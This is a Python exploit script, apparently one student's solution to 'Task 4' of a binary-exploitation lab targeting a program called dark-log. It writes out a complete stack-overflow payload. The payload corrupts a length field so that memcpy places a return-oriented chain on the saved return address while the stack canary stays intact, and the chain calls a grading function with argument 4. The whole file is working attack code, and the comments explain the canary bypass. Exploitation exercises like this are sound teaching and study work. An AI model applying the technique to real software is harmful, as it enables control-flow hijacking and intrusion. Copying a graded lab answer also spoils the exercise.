#!/usr/bin/env python3
"""Task 4: bypass the canary in attack/dark-log.

gets() fills expression, logMsg, len and pad but stops before the canary.
memcpy(logMsg + len, expression, 128) with len = 0xa8 lands exactly on the
saved return address, so the chain replaces it while the canary stays intact.
"""
import sys

RET = 0x4018A4        # ret
POP_RDI = 0x4018A3    # pop rdi; ret
GRADE_EVAL = 0x401677

chain = b""
chain += RET.to_bytes(8, "little")
chain += POP_RDI.to_bytes(8, "little")
chain += (4).to_bytes(8, "little")
chain += GRADE_EVAL.to_bytes(8, "little")
chain = chain.ljust(0x80, b"A")

payload = b""
payload += chain                          # expression[0x00:0x80], memcpy source
payload += b"B" * 0x80                    # logMsg[0x80:0x100]
payload += (0xA8).to_bytes(4, "little")   # len = 0xa8 -> dest = rbp + 8
payload += b"C" * 8                       # pad, stops 12 bytes before the canary
payload += b"\n"

assert len(payload) == 0x10D
sys.stdout.buffer.write(payload)
